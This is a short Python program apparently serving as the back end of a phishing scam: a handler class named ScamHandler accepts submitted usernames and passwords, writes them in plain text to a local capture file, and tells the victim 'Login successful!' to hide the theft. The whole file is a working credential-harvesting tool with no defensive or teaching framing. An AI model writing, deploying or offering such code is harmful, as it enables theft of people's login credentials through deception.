from http.server import SimpleHTTPRequestHandler, HTTPServer
import json
import urllib.parse

class ScamHandler(SimpleHTTPRequestHandler):
    def do_POST(self):
        content_length = int(self.headers['Content-Length'])
        post_data = self.rfile.read(content_length)
        data = json.loads(post_data)

        username = data.get('username')
        password = data.get('password')

        # Log the captured data
        with open('captured_data.txt', 'a') as f:
            f.write(f"Username: {username}, Password: {password}\n")

        self.send_response(200)
        self.send_header('Content-type', 'application/json')
        self.end_headers()
        response = {
            'message': 'Login successful!'
        }
        self.wfile.write(json.dumps(response).encode('utf-8'))

def run(server_class=HTTPServer, handler_class=ScamHandler, port=8000):
    server_address = ('', port)
    httpd = server_class(server_address, handler_class)
    print(f'Starting httpd server on port {port}')
    httpd.serve_forever()

if __name__ == '__main__':
    run()